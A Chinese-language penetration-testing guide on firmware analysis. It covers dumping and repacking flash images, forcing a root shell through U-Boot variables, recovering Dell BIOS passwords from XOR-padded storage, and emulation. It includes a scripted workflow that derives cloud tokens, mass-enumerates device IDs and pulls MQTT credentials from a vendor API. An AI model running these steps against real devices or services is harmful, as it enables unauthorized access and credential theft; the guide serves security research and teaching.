# <span class="translation-source-anchor" id="firmware-analysis"></span>固件分析

{{#include ../../banners/hacktricks-training.md}}

有关 DDS/RTPS 服务访问链中的固件解密步骤，请参阅[Unitree UPK 复合枢轴](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access)。

## <span class="translation-source-anchor" id="introduction"></span>**简介**

### <span class="translation-source-anchor" id="related-resources"></span>相关资源

有关通过暴露的硬件接口获取固件的信息，请参阅[借助 UART 控制台转储固件](../hardware-hacking/uart.md#dumping-firmware-with-uart-console)和[转储 SPI 闪存](../hardware-hacking/spi.md#dumping-firmware-from-eeproms)。有关在访问控制台之前，于启动时重复采集 UART 数据，请参阅[通过 SCPI 控制电源并使用示波器采集](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi)。

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

固件是至关重要的软件，它通过管理并促进硬件组件与用户交互的软件之间的通信，确保设备正常运行。固件存储在永久性存储器中，因此设备从开机时起便能访问重要指令，进而启动操作系统。检查固件并在必要时进行修改，是识别安全漏洞的关键步骤。<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**收集信息**

**收集信息**是了解设备构成及其所用技术的关键第一步。此过程包括收集以下数据：

- CPU 架构及其运行的操作系统
- 引导加载程序的详细信息
- 硬件布局和数据手册
- 代码库指标和源代码位置
- 外部库及其许可证类型
- 更新历史和监管认证
- 架构和流程图
- 安全评估及已发现的漏洞

为此，**开源情报 (OSINT)** 工具非常有用；此外，还可以通过人工和自动化审查流程，分析所有可用的开源软件组件。[Coverity Scan](https://scan.coverity.com) 和 [Semmle 的 LGTM](https://lgtm.com/#explore) 等工具提供免费的静态分析，可用于发现潜在问题。

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**获取固件**

可以通过多种方式获取固件，每种方式的复杂程度各不相同：

- **直接**从源头（开发者、制造商）获取
- 按照提供的说明**构建**它
- 从官方支持网站**下载**
- 利用 **Google dork** 查询查找托管的固件文件
- 直接访问**云存储**，使用 [S3Scanner](https://github.com/sa7mon/S3Scanner) 等工具
- 通过中间人技术拦截**更新**
- 通过 **UART**、[**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) 或 **PICit** 等连接从设备中**提取**
- 在设备通信中**嗅探**更新请求
- 识别并使用**硬编码的更新端点**
- 从引导加载程序或网络中**转储**
- 其他方法都无效时，使用适当的硬件工具**拆下并读取**存储芯片

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>仅有 UART 日志：通过闪存中的 U-Boot 环境变量强制启动 root shell

如果 UART RX 被忽略（仅输出日志），仍可通过离线**编辑 U-Boot 环境变量数据块**来强制启动 init shell：<sup>[[6]](#references)</sup>

1. 使用 SOIC-8 夹和编程器（3.3V）转储 SPI 闪存：
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. 找到 U-Boot 环境变量分区，编辑 `bootargs` 以加入 `init=/bin/sh`，并**重新计算 U-Boot 环境变量数据块的 CRC32**。
3. 仅重新刷写环境变量分区并重启；UART 上应该会出现 shell。

这适用于引导加载程序 shell 已禁用、但可通过外部闪存访问写入环境变量分区的嵌入式设备。

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>通过 Firewall 复制任务泄露受保护代码

某些 MCU 允许未受保护的应用程序代码调用受保护区域网关，而不是直接读取受保护的 Flash。获得应用程序代码执行权限后，应将每个网关任务作为独立的内存传输原语进行检查。在 Cypherock X1 案例中，STM32L4 Firewall 调用门接受一个任务、一个外部 `data` 指针、一个长度以及一个受保护的 `address`。一个写入任务未能拒绝指向 Firewall Code 的 `data` 源指针。调用方无法直接读取该代码，但网关本身可以将其复制到受保护的非易失性存储中，而获准的读取任务可以读取该存储。<sup>[[15]](#references)</sup>

要复现此类泄露，请找到一个可写的受保护存储页及其对应的读取任务，将写入源设置为连续的受保护代码地址，然后读回暂存的字节。重复写入前先检查存储介质：本案例使用的是 Flash，因此需要先擦除页面才能再次使用。研究人员使用了一个例程来擦除并恢复有效的 Secure Data Storage 内容，然后将代码暂存到剩余的空闲空间中，而不是覆盖钱包数据。这需要在 MCU 上执行代码，并且存在可访问的调用门；这并非未经身份验证的主机可直接绕过读取限制。<sup>[[15]](#references)</sup>

恢复出的代码可能暴露[固件更新和启动完整性方面的信任缺口](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata)。<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>分析固件

现在你**已经拿到固件**，接下来需要提取相关信息，了解应如何处理它。可以使用以下工具：

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

如果用这些工具没找到多少内容，可以用 `binwalk -E <bin>` 检查镜像的**熵**。如果熵较低，镜像很可能没有加密；如果熵较高，则很可能经过了加密（或某种压缩）。

此外，你还可以使用这些工具提取**固件中嵌入的文件**：


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

或者使用[**binvis.io**](https://binvis.io/#/)（[代码](https://code.google.com/archive/p/binvis/)）检查文件。

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>外部闪存中的原始显示资源

外部 SPI 转储不一定就是 MCU 的可执行固件。对于 Cortex-M 目标设备，请将每个候选代码区域的起始位置与设备内存映射进行比较：正常的向量表通常以合理的 SRAM 栈指针和位于可执行内存中的复位处理程序地址开头。仅凭偏移量 0 处缺少向量表，并不能证明整个芯片都没有代码；还要检查其他偏移量和启动配置。如果 `binwalk` 未找到容器，请检查原始字节，并将[解码后的 SPI 捕获数据](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer)中的闪存读取地址与加载新屏幕的操作关联起来。<sup>[[14]](#references)</sup>

对于显示资源区域，请尝试不同的像素格式和尺寸，而不要想当然地认为它是 PNG/JPEG。所引用的设备使用**80×160 RGB565 小端序**帧：每像素两个字节，因此每帧为**25,600 字节**（25 KiB），而不是 24 千比特。解码后的闪存读取地址确定了屏幕资源的偏移量；研究人员使用 `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb` 转换准备好的图像，并在原始转储中替换了大小相同的资源， 使用 `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` 将其写入，并确认显示屏上出现了新图像。这证明了*外部显示资源*可写入，并不意味着提取或重新刷写了 MCU 的内部固件。保留原始转储，并在写入前核实尺寸、字节序、偏移量和替换长度。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>差分闪存分析与可恢复的 XOR 密钥存储

如果固件设置没有已记录的存储格式，首先对闪存进行多次一致的读取，更改**一个且仅一个**设置，再次转储整个芯片并比较各偏移量。使用受控值重复实验，可以将该设置与计数器和写入元数据区分开来；如果数据出现在新偏移量而非原位变化，则表明存储采用了只追加或日志结构。保留已删除或已标记为墓碑的条目，因为其中的有效载荷字节可能仍可恢复。<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

找到该区域后，使用 `binwalk` 等工具提取固件模块，并在 Ghidra 中逆向分析写入器和验证器。应在代码中确认字段边界、填充、密钥索引和密钥派生方式，而不要仅凭密文模式推断方案。<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>从加密的零填充中恢复密钥

如[基于 XOR 的加密](../../crypto/symmetric/#xor-based-encryption)中所述，已知明文会揭示相同偏移处的密钥流字节。当固定大小字段的零填充覆盖重复 XOR 密钥的每个索引时，暴露尤其严重：加密后的填充会直接揭示这些密钥字节，因为 `0x00 XOR key_byte = key_byte`。如果覆盖了每个密钥索引，就可以从密文尾部还原密钥，并解密已填入数据的字节。<sup>[[12]](#references)</sup>

戴尔易受攻击的 DVAR BIOS 密码格式就是一个具体示例：32 字节字段中的字节 `0` 为明文，而字节 `1..31` 使用一个循环重复的 20 字节密钥。<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

密码长度为 `L` 时，位置 `L..31` 在进行 XOR 之前为零。当 `L <= 12` 时，这些位置会覆盖每个密钥索引，因此无需暴力破解即可还原完整密钥和密码：<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>从历史记录中提取密钥

不要单独分析每条记录。DVAR 密钥的派生方式大致为 `modified_md5(device_seed || variable_GUID || password[0])`：设备种子和 GUID 固定不变，唯一依赖密码的输入是明文的第一个字节。因此，每台设备最多只有 256 个密钥，并且以相同字节开头的记录会共用一个密钥。按该字节对活动记录和已删除记录分组；短的历史记录可能通过填充泄露完整密钥，从而解密当前较长的记录，即使后者自身的填充不足以泄露密钥。因此，如果密码轮换时旧密文只是被标记为删除而未擦除，反而可能扩大暴露风险。<sup>[[12]](#references)</sup>

[`dellpwn`](https://github.com/R3n5k1/dellpwn) 工具可定位 DVAR、验证候选记录、还原密码，并显示原始存储字节/密钥字节。可从代码检出目录构建该工具，并按以下步骤扫描经过验证的闪存映像：<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

对于自定义解析器，可通过记录结构、可打印字符约束、零填充检查、密钥熵以及密钥循环回绕处的一致性来排除误报。如果多次转储显示每次写入都有少量位翻转，可枚举观察到的掩码，并依据这些约束对修正结果排序；但应将有歧义的字符标示出来，而不要把启发式结果当作精确还原结果。<sup>[[12]](#references)</sup>

密码验证器应存储加盐、经过迭代的一次性哈希，而非可逆密文；采用日志结构的存储系统则应安全移除已被取代的机密数据。<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>获取文件系统

使用前面介绍过的工具（如 `binwalk -ev <bin>`），你应该已经能够**提取文件系统**。\
Binwalk 通常会将其提取到一个**以文件系统类型命名的文件夹**中，通常是以下类型之一：squashfs、ubifs、romfs、rootfs、jffs2、yaffs2、cramfs、initramfs。

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>手动提取文件系统

有时，binwalk 的签名库中**没有该文件系统的魔数**。遇到这种情况，可使用 binwalk **查找文件系统偏移量，并从二进制文件中裁取压缩的文件系统**，然后按照文件系统类型，使用以下步骤**手动提取**文件系统。

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

运行以下用于裁取 Squashfs 文件系统的 **dd 命令**。

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

也可以运行以下命令。

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- 对于 squashfs（在上述示例中使用）

`$ unsquashfs dir.squashfs`

之后，文件会位于“`squashfs-root`”目录中。

- CPIO 归档文件

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- 对于 jffs2 文件系统

`$ jefferson rootfsfile.jffs2`

- 适用于 ubifs 文件系统与 NAND 闪存

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>在原始闪存映像中重新打包 SquashFS 根文件系统

要修改原始闪存转储中的 SquashFS 根文件系统，请从目标设备的分区表中获取分区的起始位置和长度，然后仅提取该区域。在有文档记载的 128 MiB Contra Pocket Player 转储中，根文件系统从 LBA 32768 开始，包含 133120 个 512 字节扇区（65 MiB）。使用原始 gzip 压缩方式和 131072 字节的块大小重新构建。在将其写入完整转储的副本之前，检查结果是否适合该分区。最终的 RockUSB 写入操作因设备而异；此工作流程不会绕过其他设备上的固件签名检查。<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

提取和重新打包时请使用区分大小写的文件系统。此根文件系统同时包含 `libMali.so` 和 `libmali.so` 符号链接。在不区分大小写的 macOS 卷上，`unsquashfs` 无法同时创建这两个链接；缺少的链接可能导致重新刷写后 RetroArch 无法启动。重新构建映像前，请检查这两个链接在提取后是否都保留下来。<sup>[[20]](#references)</sup>

有关分区表的解读，请参阅 [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table)。有关签名验证的背景信息，请参阅 [固件完整性](firmware-integrity.md)。

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>重建拆分的嵌入式根文件系统

如果原始 eMMC/SSD 转储中包含有效的文件系统头，但其元数据偏移超出了标称分区范围，不要立即将其判定为损坏。嵌入式启动代码可能会通过 Device Mapper 将多个物理范围组合成实际的根设备，因此只提取一个 GPT 分区只能得到第一个片段。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>对完整介质映像进行初步排查

首先确认采集已完成、文件大小稳定，并且没有写入程序仍在占用该映像。如果文件名中编码了起始/结束地址，请将该范围与实际字节数进行比较。以只读模式恢复 GPT，并且只挂接所需范围；**不要**在工作站上对不可信的物理卷运行 `vgchange -ay`，因为可能发生卷组冲突和意外写入。<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

如果原始 init 逻辑或 LVM 堆栈必须访问完整映像，最好使用一次性虚拟机。标准启动分区中的历史启动日志尤其有用：引导加载程序可能记录了专有容器的偏移、组件长度、槽位选择、对齐规则和签名验证信息。使用这些值提取嵌入式命令行、内核和 initramfs，然后分别使用 `file`、魔数和 `binwalk` 验证每个输出；读取到容器末尾可能会意外地将 initrd、ACPI 对象、或签名附加到内核上。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>恢复启动时的块映射

提取内核的 initramfs，并逆向分析其中的 `/init` 及任何存储库。在 [逆向工具与基本方法](../../reversing/reversing-tools-basic-methods/) 中，跟踪 `/proc/cmdline`、`/dev/mapper/`、`dmsetup`、`BLKGETSIZE64` 和分区路径的字符串引用；然后追踪选择活动 A/B 槽位并构建映射表的代码。radare2 的实用入门命令包括 `r2 -A init`、`afl`、`pdf @ main` 和 `pdf @ fcn.xxxxx`。<sup>[[9]](#references)</sup>

linear 目标会将虚拟设备的连续范围映射到一个或多个后备设备的范围。恢复出的双段映射表通常具有以下形式（所有位置和长度均以 512 字节扇区为单位）：<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

精确复现机器码中的运算，包括整数宽度、移位和单位换算。例如，以下表达式会先将字节大小向下取整到 4-KiB 边界，然后再换算为 512 字节扇区；如果分区未按页对齐，将其替换为 `p4_bytes // 512` 会使所选尾部偏移 `p4_bytes % 4096`。<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

按映射表中的顺序，以有界分块方式复制各范围，重建平面分析映像，而不是将完整的介质转储加载到内存中。这样也能避免创建主机端的映射器设备。将 GPT 得出的偏移、反向计算的扇区数和最终输出长度分别作为独立断言。<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>区分损坏与固定的重建误差

对于 SquashFS，在运行 `unsquashfs` 之前，检查 `hsqs` 魔数，并解码超级块偏移 40 处的小端序 64 位 `bytes_used` 字段。如果多个互不相关的结构都无法提取，请在预期位置附近搜索较大的窗口，并要求候选结构具有强有力的结构特征：可解压的元数据块、多个连续有效的目录项、合理的 inode 字段、与 inode 数量相符的根 inode，或有效的完整性元数据结构。单个神奇匹配并不足以得出结论。<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

如果同一个有符号偏移量能让多个独立结构变得有效——例如目录元数据和 verity 记录——那么更可能是系统性的段起始位置错误，而不是缺少字节。回头检查反向运算，并在尝试恢复孤立数据或修补文件系统元数据之前，留意被丢弃的余数、符号位、溢出以及扇区/页舍入问题。<sup>[[9]](#references)</sup>

最后，应将不同的保护边界区分开来：由 TPM 密封的 LUKS 卷保护数据机密性，而签名的 dm-verity 映射则保护根文件系统完整性。软件 TPM 无法恢复绑定到原始物理 TPM 的密封密钥；通过省略 verity 验证的、仅用于研究的 init 启动修改过的 SquashFS，也不会伪造其签名或破坏 dm-verity。<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>分析固件

获取固件后，必须对其进行剖析，以了解其结构和潜在漏洞。此过程需要使用各种工具来分析固件映像并从中提取有价值的数据。

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>初步分析工具

有关更多固件分析工具和阅读资料，请参阅[第三方工具和资源中的固件部分](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware)。

本文提供了一组命令，用于初步检查二进制文件（称为`<bin>`）。这些命令有助于识别文件类型、提取字符串、分析二进制数据，并了解分区和文件系统的详细信息：

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

要评估映像是否加密，可使用`binwalk -E <bin>`检查其**熵**。熵较低表明可能未加密，而熵较高则表明可能经过加密或压缩。

要提取**嵌入式文件**，建议使用相关工具和资源，例如**file-data-carving-recovery-tools**文档以及用于检查文件的**binvis.io**。

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>提取文件系统

通常可以使用`binwalk -ev <bin>`提取文件系统，提取内容往往会放在以文件系统类型命名的目录中（例如 squashfs、ubifs）。但是，如果**binwalk**因缺少魔数而无法识别文件系统类型，就需要手动提取。这包括使用`binwalk`定位文件系统偏移量，然后使用`dd`命令提取文件系统：

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

之后，根据文件系统类型（例如 squashfs、cpio、jffs2、ubifs），使用不同的命令手动提取其内容。

### <span class="translation-source-anchor" id="filesystem-analysis"></span>文件系统分析

提取文件系统后，便可开始查找安全漏洞。重点检查不安全的网络守护进程、硬编码凭据、API 端点、更新服务器功能、未编译的代码、启动脚本，以及可供离线分析的编译二进制文件。

应检查的**关键位置**和**项目**包括：

- **etc/shadow**和**etc/passwd**中的用户凭据
- **etc/ssl**中的 SSL 证书和密钥
- 可能存在漏洞的配置文件和脚本文件
- 可供进一步分析的嵌入式二进制文件
- 常见的物联网设备 Web 服务器和二进制文件

有几种工具可帮助发现文件系统中的敏感信息和漏洞：

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) 和 [**Firmwalker**](https://github.com/craigz28/firmwalker)：用于搜索敏感信息
- [**固件分析与比较工具（FACT）**](https://github.com/fkie-cad/FACT_core)：用于全面分析固件
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer)、[**ByteSweep**](https://gitlab.com/bytesweep/bytesweep)、[**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go)、以及 [**EMBA**](https://github.com/e-m-b-a/emba)：用于静态和动态分析

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>编译后二进制文件的安全检查

必须检查文件系统中的源代码和编译后的二进制文件，查找漏洞。**checksec.sh** 等 Unix 二进制文件检查工具，以及 **PESecurity** 等 Windows 二进制文件检查工具，可帮助识别可能遭到利用的未受保护二进制文件。

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>通过派生的 URL 令牌获取云配置和 MQTT 凭据

许多物联网集线器会从如下形式的云端点获取各设备的配置：<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

在分析固件时，你可能会发现 `<token>` 是使用硬编码密钥根据设备 ID 在本地生成的，例如：

- token = MD5( deviceId || STATIC_KEY )，并以大写十六进制表示

这种设计意味着，任何获知 deviceId 和 STATIC_KEY 的人都可以重建 URL 并获取云配置，其中往往会泄露明文 MQTT 凭据和主题前缀。

实用工作流程：

1) 从 UART 启动日志中提取 deviceId

- 连接 3.3V UART 适配器（TX/RX/GND）并捕获日志：

```bash
picocom -b 115200 /dev/ttyUSB0
```

- 查找打印云配置 URL 模式和代理地址的行，例如：

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) 从固件中恢复 STATIC_KEY 和令牌算法

- 将二进制文件载入 Ghidra/radare2，并搜索配置路径（"/pf/"）或 MD5 的使用。
- 确认算法（例如 MD5(deviceId||STATIC_KEY)）。
- 在 Bash 中派生令牌，并将摘要转换为大写：

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) 获取云配置和 MQTT 凭据

- 拼接 URL 并使用 curl 获取 JSON；再用 jq 提取机密信息：

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) 利用明文 MQTT 和薄弱的主题 ACL（如果存在）

- 使用恢复的凭据订阅维护主题并查找敏感事件：

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) 枚举可预测的设备 ID（经授权后大规模执行）

- 许多生态系统会将厂商 OUI、产品和类型字节与顺序递增的后缀组合起来。
- 你可以遍历候选 ID，以编程方式推导令牌并获取配置：

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

备注
- 尝试大规模枚举前，务必先取得明确授权。
- 在可行时，优先采用仿真或静态分析来恢复机密，避免修改目标硬件。


固件仿真可对设备运行或单个程序进行**动态分析**。这种方法可能会遇到硬件或架构依赖方面的挑战，但可以将根文件系统或特定二进制文件传输到架构和字节序相匹配的设备（例如 Raspberry Pi）， 或传输到预先构建的虚拟机，以便进行进一步测试。

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>仿真单个二进制文件

检查单个程序时，确定其字节序和 CPU 架构至关重要。

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>MIPS 架构示例

要仿真 MIPS 架构的二进制文件，可以使用以下命令：

```bash
file ./squashfs-root/bin/busybox
```

安装所需仿真工具的命令如下：

```bash
sudo apt-get install qemu qemu-user qemu-user-static qemu-system-arm qemu-system-mips qemu-system-x86 qemu-utils
```

对于 MIPS（大端序），使用 `qemu-mips`；对于小端序二进制文件，则使用 `qemu-mipsel`。

#### <span class="translation-source-anchor" id="arm-architecture-emulation"></span>ARM 架构仿真

ARM 二进制文件的处理过程类似，使用 `qemu-arm` 仿真器进行仿真。

### <span class="translation-source-anchor" id="full-system-emulation"></span>全系统仿真

[Firmadyne](https://github.com/firmadyne/firmadyne)、[Firmware Analysis Toolkit](https://github.com/attify/firmware-analysis-toolkit) 等工具可用于完整固件仿真，实现流程自动化并辅助动态分析。

### <span class="translation-source-anchor" id="reconstructing-split-and-verified-root-filesystems-for-emulation"></span>重建拆分并经过验证的根文件系统以进行仿真

如果 SquashFS 超级块可读，但 inode、目录或片段表的偏移量不可能成立，请不要立即修补 `unsquashfs`。应逆向分析早期启动二进制文件，并复现其构建的块设备图：嵌入式系统可能会提供一个名义上的根分区，却通过 `dm-linear` 映射，将从另一分区借用的扇区追加进去，从而构建出真正的文件系统。即使后续所有元数据块都发生了偏移，仅检查超级块也可能通过。<sup>[[11]](#references)</sup>

严格保留固件中的算术运算。尤其要确认长度的单位是字节、512 字节扇区还是 4 KiB 页面；按原有顺序复现移位和截断操作；并考虑 A/B 布局中依赖于 bank 的尾部区域。例如，`(partition_bytes >> 12) << 3`首先截断到 4 KiB 边界，然后才将结果换算为 512 字节扇区；如果将其替换为`partition_bytes // 512`，追加区域的位置可能会偏移几千字节，导致所有后续 SquashFS 表损坏。<sup>[[11]](#references)</sup>

一种实用的验证流程：<sup>[[11]](#references)</sup>

1. 从 verifier/init 二进制文件中恢复每个`dm-linear`分段的源设备、起始扇区和长度。
2. 拼接或映射这些区段，但不要改变其对齐语义。
3. 如果提取仍然失败，只在预测边界附近的小范围内搜索，并要求连续出现多个有效的元数据结构，而不是仅凭一个看似合理的超级块就认定成功。
4. 使用未修改的`unsquashfs`处理重建后的镜像；成功遍历所有目录和片段，比`unsquashfs -stat`更能说明问题。

#### <span class="translation-source-anchor" id="analyst-controlled-dm-verity-replacement"></span>由分析人员控制的 dm-verity 替换

当分析人员控制 QEMU 内核、initramfs 和虚拟磁盘时，可以用一个小型静态链接 init 替换厂商用于验证的 PID 1，从而启动修改后的根文件系统。这是**实验室中的启动链替换**，并非攻破 dm-verity、其 RSA 签名、Secure Boot 或 TPM 密封密钥。<sup>[[11]](#references)</sup>

替换用的 init 应复现原启动路径中的实际操作：挂载`devtmpfs`，调用`setsid()`，将`/dev/console`连接到文件描述符 0–2，挂载`/proc`和`/sys`，等待提供的块设备， 以只读方式挂载修改后的根文件系统，卸载旧根文件系统的伪文件系统，将新挂载点移动到`/`，执行`chroot`，然后通过`execve()`启动固件原有的`/sbin/init`。在`MS_MOVE` **之前**卸载`/dev`、`/proc`和`/sys`，可以避免意外卸载属于新根文件系统的挂载点。<sup>[[11]](#references)</sup>

将可变设备状态与修改后的只读根文件系统分开保存。qcow2 覆盖层可以保留原始磁盘的 LVM 状态，而另一块只读 virtio 磁盘则提供修改后的 SquashFS：<sup>[[11]](#references)</sup>

```bash
qemu-img create -f qcow2 -F raw -b emmc.raw overlay.qcow2
qemu-system-x86_64 ... -kernel bzImage -initrd custom-initramfs.cpio.gz \
  -drive if=none,id=emmc,format=qcow2,file=overlay.qcow2 \
  -device sdhci-pci -device sd-card,drive=emmc \
  -drive if=virtio,format=raw,readonly=on,file=rootfs-edited.squashfs
```

#### <span class="translation-source-anchor" id="offline-image-state-debugging"></span>离线调试镜像状态

如果启动缓慢、启动脚本具有破坏性，或控制台日志不可靠，导致故障难以定位，就在虚拟机外检查持久化状态。切勿挂载正在运行的虚拟机正在使用的覆盖层；使用`qemu-nbd`将其导出，将 LVM 发现范围限制为目标 NBD 分区，并在断开连接前停用卷组。<sup>[[11]](#references)</sup>

```bash
sudo modprobe nbd max_part=16
sudo qemu-nbd --connect=/dev/nbd0 overlay.qcow2
sudo vgscan --config 'devices { filter = ["a|/dev/nbd0p4|", "r|.*|"] }'
# inspect/fsck/mount the discovered logical volumes
sudo vgchange -an VG_NAME
sudo qemu-nbd --disconnect /dev/nbd0
```

